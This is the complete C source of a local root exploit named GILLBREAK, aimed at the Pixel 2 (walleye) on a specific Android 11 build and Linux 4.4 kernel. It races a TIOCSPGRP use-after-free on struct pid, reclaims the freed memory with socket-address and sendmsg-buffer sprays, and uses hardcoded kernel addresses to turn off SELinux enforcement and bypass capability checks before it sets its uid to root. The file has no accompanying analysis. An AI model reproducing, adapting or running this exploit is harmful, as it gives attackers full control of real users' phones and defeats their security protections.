/* GILLBREAK — walleye / Pixel 2 Android 11 final-build root exploit.
 *
 * Target:
 *   google/walleye/walleye:11/RP1A.201005.004.A1/6934943:user/release-keys
 *   Linux 4.4.223-g52750b8f2138-ab6846512
 *
 * Flow: TIOCSPGRP pid UAF -> reclaim freed struct pid with unix_address ->
 * place live CLONE_THREAD pid at that slot -> close(acc) frees it -> blocked
 * sendmsg control buffers reclaim it with a fake level=1 struct pid ->
 * child exit runs free_pid(fake), zeroing selinux_enforcing and unlinking
 * cap_capable from the capable hook list. */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <stddef.h>
#include <unistd.h>

#define ADDRLEN 88
#define O_TASKS1 (0x10-0x0e)
#define O_TASKS2 (0x18-0x0e)
#define O_NR (0x30-0x0e)
#define O_NS (0x38-0x0e)
#define O_CHAIN (0x40-0x0e)
#define O_TAG (0x54-0x0e)
#define MAGIC_NR 0x4d414731u
#define FAKE_NR 2u

#define INIT_PID_NS_S 0xffffff800a0c00d8ULL
#define SELINUX_ENFORCING_S 0xffffff800a46e548ULL
#define SECURITY_HOOK_HEADS_S 0xffffff800a0efc00ULL
#define CAPABILITY_HOOKS_S 0xffffff800a0ef9b8ULL
#define SELINUX_HOOKS_S 0xffffff800a0f43c0ULL

#define F_ARM 0
#define F_RDY0 1
#define F_RDY1 2
#define F_STOP 3
#define F_CALL_OK 4
#define F_BAD 5
#define F_DONE0 6
#define F_DONE1 7
#define F_GO 8

#define NSEND 6
#define SF_CPU 0
#define SF_PIN 1
#define SF_PINNED 2
#define SF_GO 3
#define SF_ABOUT 4
#define SF_DONE 5
#define SF_RET 6
#define SF_ERR 7
#define S_SND_BASE 16
#define S_SND(i,f) (S_SND_BASE + (i)*8 + (f))
#define S_CHECK_PID 8
#define S_CHECK_ACK 9
#define S_THREAD_TID 10
#define S_THREAD_PID 11
#define S_PRE_GETTID 13
#define S_POST_GETTID 14
#define S_READY 64
#define S_WAKE 640
#define S_EXIT 1216
#define MAXKIDS 16
#define FUTEX_WAIT 0
#define FUTEX_WAKE 1

static volatile int *flags;
static volatile int *syncp;
static volatile pid_t req_pgrp;
static int m1=-1,s1=-1;
static int logfd=-1;
static int tcp_cls[NSEND], tcp_acs[NSEND];
static int win_round=-1; static int leftsp[24]; static int nleft=0; static int diag_vpeer=-99; static int diag_vbind=-99; static int diag_cc[16], diag_g[16]; static int diag2_peer=-99, diag2_bind=-99; static int diag_f1_peer=-99, diag3_bind=-99, diag3_peer=-99;
static int futex_wait_flag(volatile int *p, int val){ return syscall(SYS_futex,(void*)p,FUTEX_WAIT,val,NULL,NULL,0); }
static int futex_wake_flag(volatile int *p, int n){ return syscall(SYS_futex,(void*)p,FUTEX_WAKE,n,NULL,NULL,0); }
static unsigned long long g_slide=0;
static unsigned char fake128[128];
static char lstname[40];

static void pin(int c){cpu_set_t s;CPU_ZERO(&s);CPU_SET(c,&s);sched_setaffinity(0,sizeof(s),&s);}
static void detach(void){int n=open("/dev/null",O_RDWR);if(n>=0){dup2(n,0);dup2(n,1);dup2(n,2);}}
#define LOGF(...) do{if(logfd>=0){dprintf(logfd,__VA_ARGS__);fsync(logfd);}}while(0)

static void build_name(struct sockaddr_un *sa, unsigned long long ns, unsigned int tag, unsigned int nrval){
    memset(sa,0,sizeof *sa); sa->sun_family=AF_UNIX; sa->sun_path[0]=0;
    memset(sa->sun_path+1,0x41,ADDRLEN-1);
    memset(sa->sun_path+O_TASKS1,0,8); memset(sa->sun_path+O_TASKS2,0,8);
    memcpy(sa->sun_path+O_NR,&nrval,4);
    memcpy(sa->sun_path+O_NS,&ns,8);
    memset(sa->sun_path+O_CHAIN,0,16);
    memcpy(sa->sun_path+O_TAG,&tag,4);
}
static int peer_pid(int fd){struct ucred cr; socklen_t l=sizeof cr; memset(&cr,0,sizeof cr);
    if(getsockopt(fd,SOL_SOCKET,SO_PEERCRED,&cr,&l)!=0) return -1; return cr.pid;}

#define THREAD_STACK_SZ (64*1024)
static char *thread_stack;
static int carriers[32]; static int ncar=0;
static int thread_fn(void *arg){
    (void)arg;
    long tid=syscall(SYS_gettid);
    long tpid=syscall(SYS_getpid);
    syncp[S_THREAD_TID]=(int)tid;
    syncp[S_THREAD_PID]=(int)tpid;
    __sync_synchronize();
    syncp[S_READY]=1;
    while(syncp[S_WAKE]==0){
        syscall(SYS_futex,(void*)&syncp[S_WAKE],FUTEX_WAIT,0,NULL,NULL,0);
    }
    syncp[S_PRE_GETTID]=1; __sync_synchronize();
    long t2=syscall(SYS_gettid);
    syncp[S_POST_GETTID]=(int)t2;
    syncp[S_CHECK_PID]=(int)t2;
    __sync_synchronize();
    syncp[S_CHECK_ACK]=1;
    while(syncp[S_EXIT]==0){
        syscall(SYS_futex,(void*)&syncp[S_EXIT],FUTEX_WAIT,0,NULL,NULL,0);
    }
    syscall(SYS_exit,0);
    for(;;) pause();
    return 0;
}

static void caller(int fd, int idx){
    for(;;){
        if(flags[F_STOP]) _exit(0);
        while(!flags[F_ARM]){ if(flags[F_STOP]) _exit(0); usleep(100); }
        flags[F_RDY0+idx]=1;
        while(!flags[F_GO]){ if(flags[F_STOP]) _exit(0); }
        pid_t pg=req_pgrp;
        int r=ioctl(fd,TIOCSPGRP,&pg);
        if(r==0) __sync_fetch_and_add(&flags[F_CALL_OK],1); else __sync_fetch_and_add(&flags[F_BAD],1);
        flags[F_DONE0+idx]=1;
        while(flags[F_ARM]){ if(flags[F_STOP]) _exit(0); }
    }
}

static int make_tcp_full(int idx){
    int ls=socket(AF_INET,SOCK_STREAM,0);
    if(ls<0) return -1;
    struct sockaddr_in sa; memset(&sa,0,sizeof sa); sa.sin_family=AF_INET; sa.sin_addr.s_addr=htonl(0x7f000001); sa.sin_port=0;
    if(bind(ls,(struct sockaddr*)&sa,sizeof sa)||listen(ls,4)) return -1;
    socklen_t sl=sizeof sa; if(getsockname(ls,(struct sockaddr*)&sa,&sl)) return -1;
    int cl=socket(AF_INET,SOCK_STREAM,0); if(cl<0) return -1;
    if(connect(cl,(struct sockaddr*)&sa,sizeof sa)) return -1;
    int ac=accept(ls,NULL,NULL); if(ac<0) return -1;
    close(ls);
    int snd=4096, rcv=4096;
    setsockopt(cl,SOL_SOCKET,SO_SNDBUF,&snd,sizeof snd);
    setsockopt(ac,SOL_SOCKET,SO_RCVBUF,&rcv,sizeof rcv);
    fcntl(cl,F_SETFL,fcntl(cl,F_GETFL)|O_NONBLOCK);
    static char buf[4096]; memset(buf,'A',sizeof buf);
    int stalls=0; long total=0;
    for(int i=0;i<200000 && stalls<50;i++){
        ssize_t n=send(cl,buf,sizeof buf,MSG_NOSIGNAL);
        if(n>0){ total+=n; stalls=0; continue; }
        if(errno==EAGAIN||errno==EWOULDBLOCK){ stalls++; usleep(2000); continue; }
        break;
    }
    fcntl(cl,F_SETFL,fcntl(cl,F_GETFL)&~O_NONBLOCK);
    if(stalls<50) return -1;
    /* verify blocking with a short-lived probe child */
    pid_t p=fork();
    if(p==0){
        char b='x'; struct iovec iov={&b,1}; struct msghdr mh; memset(&mh,0,sizeof mh);
        mh.msg_iov=&iov; mh.msg_iovlen=1; mh.msg_control=fake128; mh.msg_controllen=128;
        errno=0; ssize_t r=sendmsg(cl,&mh,0);
        LOGF("TCPPROBE[%d] returned r=%zd errno=%d\n",idx,r,errno);
        _exit(r==1?0:2);
    }
    usleep(150000);
    int st; pid_t w=waitpid(p,&st,WNOHANG);
    if(w!=0) return -1;
    kill(p,SIGKILL); waitpid(p,&st,0);
    tcp_cls[idx]=cl; tcp_acs[idx]=ac;
    return 0;
}

static void build_fake(void){
    memset(fake128,0,sizeof fake128);
    uint32_t count=0x100; memcpy(fake128+0x00,&count,4);
    uint32_t level=1; memcpy(fake128+0x04,&level,4);
    uint32_t nr=FAKE_NR;
    memcpy(fake128+0x30,&nr,4);
    uint64_t ns=INIT_PID_NS_S+g_slide;
    memcpy(fake128+0x38,&ns,8);
    uint64_t next0=0;
    uint64_t pprev0=SELINUX_ENFORCING_S+g_slide;
    memcpy(fake128+0x40,&next0,8);
    memcpy(fake128+0x48,&pprev0,8);
    memcpy(fake128+0x50,&nr,4);
    memcpy(fake128+0x58,&ns,8);
    uint64_t next1=SELINUX_HOOKS_S+g_slide+0x100ULL; /* selinux_hooks[8].list */
    uint64_t pprev1=SECURITY_HOOK_HEADS_S+g_slide+0x80ULL; /* security_hook_heads.capable */
    memcpy(fake128+0x60,&next1,8);
    memcpy(fake128+0x68,&pprev1,8);
}

int main(int argc,char **argv){
    int ndecoy=(argc>1)?atoi(argv[1]):2;
    if(ndecoy<0) ndecoy=0; if(ndecoy>32) ndecoy=32;
    FILE *sf=fopen("/data/local/tmp/gillbreak.slide","r");
    if(sf){ if(fscanf(sf,"%llx",&g_slide)!=1) g_slide=0; fclose(sf); }
    pid_t G=fork();
    if(G!=0){ usleep(200000); return 0; }
    detach();
    setsid();
    pin(2);
    logfd=open("/data/local/tmp/gillbreak.log",O_WRONLY|O_CREAT|O_APPEND,0666);
    signal(SIGTTOU,SIG_IGN); signal(SIGHUP,SIG_IGN);
    struct rlimit rl; getrlimit(RLIMIT_NOFILE,&rl); rl.rlim_cur=rl.rlim_max; if(rl.rlim_cur>32000) rl.rlim_cur=32000; setrlimit(RLIMIT_NOFILE,&rl);
    flags=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    syncp=mmap(NULL,16384,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    memset((void*)flags,0,4096); memset((void*)syncp,0,16384);
    thread_stack=mmap(NULL,THREAD_STACK_SZ,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
    if(thread_stack!=MAP_FAILED) memset(thread_stack,0,THREAD_STACK_SZ);
    build_fake();
    LOGF("PWN_START G=%d slide=%#llx\n",getpid(),g_slide);
    for(int i=0;i<NSEND;i++){
        if(make_tcp_full(i)!=0){ LOGF("tcp prep %d failed errno=%d\n",i,errno); for(;;)pause(); }
    }
    for(int i=0;i<NSEND;i++){
        pid_t T=fork();
        if(T==0){
            int b=S_SND_BASE+i*8;
            pin(7);
            while(!syncp[b+SF_PIN]) usleep(10000);
            pin(syncp[b+SF_CPU]);
            syncp[b+SF_PINNED]=1;
            while(!syncp[b+SF_GO]) usleep(10000);
            syncp[b+SF_ABOUT]=1;
            char ch='x'; struct iovec iov={&ch,1}; struct msghdr mh; memset(&mh,0,sizeof mh);
            mh.msg_iov=&iov; mh.msg_iovlen=1; mh.msg_control=fake128; mh.msg_controllen=128;
            errno=0; ssize_t r=sendmsg(tcp_cls[i],&mh,0);
            int e=errno;
            syncp[b+SF_RET]=(int)r; syncp[b+SF_ERR]=e; syncp[b+SF_DONE]=1;
            for(;;) pause();
        }
    }
    pin(0);
    m1=open("/dev/ptmx",O_RDWR|O_NOCTTY);
    if(m1<0){LOGF("!ptmx %d\n",errno);for(;;)pause();}
    grantpt(m1); unlockpt(m1);
    s1=open(ptsname(m1),O_RDWR|O_NOCTTY);
    if(s1<0){LOGF("!pts %d\n",errno);for(;;)pause();}
    ioctl(s1,TIOCSCTTY,0);
    pin(2);
    snprintf(lstname,sizeof lstname,"p3lst%06d",(int)getpid());
    int ls=socket(AF_UNIX,SOCK_STREAM,0);
    struct sockaddr_un la; memset(&la,0,sizeof la); la.sun_family=AF_UNIX; la.sun_path[0]=0;
    memcpy(la.sun_path+1,lstname,strlen(lstname));
    if(ls<0||bind(ls,(struct sockaddr*)&la,offsetof(struct sockaddr_un,sun_path)+1+strlen(lstname))||listen(ls,64)){LOGF("!listen %d\n",errno);for(;;)pause();}
    pid_t helper=fork();
    if(helper==0){setpgid(0,0);detach();for(;;)pause();}
    usleep(20000);
    req_pgrp=helper;
    pid_t c[2];
    for(int i=0;i<2;i++){
        c[i]=fork();
        if(c[i]==0){detach();pin(i);signal(SIGTERM,SIG_IGN);caller(i?s1:m1,i);_exit(0);}
    }
    usleep(20000);
    /* Create carriers after T/helper/callers so only the parent (and
     * per-round victims, which are dead by scan time) holds them. */
    for(int i=0;i<32;i++){ int s=socket(AF_UNIX,SOCK_DGRAM,0); if(s>=0) carriers[ncar++]=s; }

    int owner=-1, acc=-1, rcpu_found=-1, round_win=-1;
    unsigned int tagctr=1;
    for(int round=0; round<2500 && owner<0; round++){
        int rcpu=round&1;
        pin(rcpu);
        int sp[24]; int nsp=0;
        for(int i=0;i<24;i++){ int s=socket(AF_UNIX,SOCK_DGRAM,0); if(s<0) break; sp[nsp++]=s; }
        pid_t x=fork();
        if(x==0){
            int cs=socket(AF_UNIX,SOCK_STREAM,0);
            struct sockaddr_un a2; memset(&a2,0,sizeof a2); a2.sun_family=AF_UNIX; a2.sun_path[0]=0;
            memcpy(a2.sun_path+1,lstname,strlen(lstname));
            setpgid(0,0); detach();
            connect(cs,(struct sockaddr*)&a2,offsetof(struct sockaddr_un,sun_path)+1+strlen(lstname));
            for(;;)pause();
        }
        usleep(1500);
        int a=accept(ls,NULL,NULL);
        if(a<0){kill(x,SIGKILL);waitpid(x,NULL,0);continue;}
        { pid_t pg=x; ioctl(m1,TIOCSPGRP,&pg); }
        kill(x,SIGKILL); waitpid(x,NULL,0);
        usleep(2000);
        int pdead=peer_pid(a);
        pin(2);
        flags[F_RDY0]=flags[F_RDY1]=flags[F_DONE0]=flags[F_DONE1]=0;
        __sync_synchronize(); flags[F_ARM]=1;
        for(int st=0; st<30000 && !(flags[F_RDY0]&&flags[F_RDY1]); st++) sched_yield();
        __sync_synchronize(); flags[F_GO]=1;
        for(int st=0; st<30000 && !(flags[F_DONE0]&&flags[F_DONE1]); st++) sched_yield();
        usleep(1000);
        flags[F_GO]=0; flags[F_ARM]=0;
        usleep(150000);
        int found=0;
        int pbefore=peer_pid(a);
        if(pbefore==pdead){
            int order[3]={rcpu,0,1}; int spi=0;
            for(int oi=0; oi<3 && !found; oi++){
                int cpu=order[oi];
                if(oi==1 && cpu==order[0]) continue;
                if(oi==2 && (cpu==order[0]||cpu==order[1])) continue;
                pin(cpu);
                for(int k=0;k<8;k++){
                    if(spi>=nsp) break;
                    int s=sp[spi++];
                    struct sockaddr_un sa; build_name(&sa,0,(((unsigned)getpid())*2654435761u)^(tagctr++),MAGIC_NR);
                    if(bind(s,(struct sockaddr*)&sa,ADDRLEN)!=0){ close(s); continue; }
                    int g=peer_pid(a);
                    if(g==0){ owner=s; acc=a; rcpu_found=cpu; round_win=round; nleft=nsp-spi; for(int jj=0;jj<nleft;jj++) leftsp[jj]=sp[spi+jj]; found=1; break; }
                    close(s);
                }
            }
            if(!found){ for(int j=spi;j<nsp;j++) close(sp[j]); }
        } else {
            for(int j=0;j<nsp;j++) close(sp[j]);
        }
    }
    if(owner<0){ LOGF("phase1 failed\n"); for(;;)pause(); }

    /* Now S is owner's unix_address; T waiting on CPU7. Do not log/alloc. */
    win_round = round_win;
    pin(rcpu_found);
    /* Bind carrier sockets on this CPU: each unix_address is one kmalloc-128
     * allocation on S's current slab page. Freeing owner first and then the
     * carrier sockets places the unix_address decoys above S. */
    int nd=(ndecoy<ncar)?ndecoy:ncar;
    for(int i=0;i<nd;i++){
        struct sockaddr_un dsa; build_name(&dsa,0,((unsigned)getpid())*2654435761u^(0x77000000u+(unsigned)i),MAGIC_NR);
        bind(carriers[i],(struct sockaddr*)&dsa,ADDRLEN);
    }
    close(owner);
    for(int i=0;i<nd;i++) close(carriers[i]);
    syncp[S_READY]=0;
    pid_t c_pid=clone(thread_fn,thread_stack+THREAD_STACK_SZ,
                      CLONE_VM|CLONE_FS|CLONE_FILES|CLONE_SIGHAND|CLONE_THREAD|CLONE_IO,NULL);
    for(long st=0; st<2000000 && !syncp[S_READY]; st++) sched_yield();
    int tid=syncp[S_THREAD_TID];
    int tpid=syncp[S_THREAD_PID];
    int mypid=getpid();
    int g=peer_pid(acc);
    LOGF("TEST round=%d nleft=%d ndecoy=%d nd=%d c_pid=%d tid=%d tpid=%d mypid=%d peer=%d match=%d\n",
         win_round,nleft,ndecoy,nd,(int)c_pid,tid,tpid,mypid,g,(g==tid));
    if(g!=tid){
        LOGF("TEST_FAIL\n");
        for(;;) pause();
    }
    LOGF("PLACEMENT_OK\n");

    /* Pin all senders on the target CPU before freeing S. */
    for(int i=0;i<NSEND;i++){ int b=S_SND_BASE+i*8; syncp[b+SF_CPU]=rcpu_found; syncp[b+SF_PIN]=1; }
    int allpin=1;
    for(int i=0;i<NSEND;i++){
        int b=S_SND_BASE+i*8;
        for(long st=0; st<2000000 && !syncp[b+SF_PINNED]; st++) sched_yield();
        if(!syncp[b+SF_PINNED]) allpin=0;
    }
    LOGF("R_PINNED all=%d\n",allpin);

    /* Free the live thread pid S via acc destruction, then let all senders
     * allocate blocked 128-byte control buffers. Whichever allocation lands
     * on S writes the same safe fake struct pid and stays blocked. */
    __sync_synchronize();
    close(acc);
    __sync_synchronize();
    for(int i=0;i<NSEND;i++){ int b=S_SND_BASE+i*8; syncp[b+SF_GO]=1; }
    usleep(200000);
    int nabout=0, ndone=0;
    for(int i=0;i<NSEND;i++){ int b=S_SND_BASE+i*8; if(syncp[b+SF_ABOUT]) nabout++; if(syncp[b+SF_DONE]) ndone++; }
    LOGF("R_SENDERS about=%d done=%d\n",nabout,ndone);
    if(ndone){
        for(int i=0;i<NSEND;i++){ int b=S_SND_BASE+i*8; if(syncp[b+SF_DONE]) LOGF("R_SENDER[%d] ret=%d err=%d\n",i,syncp[b+SF_RET],syncp[b+SF_ERR]); }
    }

    /* Wake child to read its pid through the reclaimed object. */
    __sync_synchronize(); syncp[S_WAKE]=1; futex_wake_flag(&syncp[S_WAKE],1);
    for(long st=0; st<2000000 && !syncp[S_CHECK_ACK]; st++) sched_yield();
    int ack=syncp[S_CHECK_ACK], cp=syncp[S_CHECK_PID];
    LOGF("TEST_RECLAIM tid=%d ack=%d child_tid=%d ok=%d\n",
         tid,ack,cp,(ack && cp==(int)FAKE_NR));
    if(!ack || cp!=(int)FAKE_NR){ LOGF("PWN_FAIL_RECLAIM\n"); for(;;) pause(); }

    /* Trigger child exit. Its release_task -> detach_pid -> free_pid(fake)
     * performs the two controlled writes (selinux_enforcing=0 and the
     * capable hook-list repair). */
    __sync_synchronize(); syncp[S_EXIT]=1; futex_wake_flag(&syncp[S_EXIT],1);
    int enf=-1;
    for(int t=0;t<300;t++){
        int fd=open("/sys/fs/selinux/enforce",O_RDONLY);
        if(fd>=0){ char ch='?'; ssize_t n=read(fd,&ch,1); close(fd); if(n==1){ if(ch=='0'){ enf=0; break; } enf=ch-'0'; } }
        usleep(10000);
    }
    LOGF("ENFORCE=%d\n",enf);
    errno=0; int rg=setresgid(0,0,0); int eg=errno;
    errno=0; int ru=setresuid(0,0,0); int eu=errno;
    LOGF("SETRES rg=%d eg=%d ru=%d eu=%d uid=%d euid=%d gid=%d egid=%d\n",
         rg,eg,ru,eu,(int)getuid(),(int)geteuid(),(int)getgid(),(int)getegid());
    if(getuid()!=0 && geteuid()!=0){
        LOGF("ROOT_FAIL\n");
        for(;;) pause();
    }
    LOGF("ROOT_READY uid=%d euid=%d gid=%d egid=%d\n",
         (int)getuid(),(int)geteuid(),(int)getgid(),(int)getegid());
    LOGF("PWN_DONE\n");
    for(;;) pause();
    return 0;
}



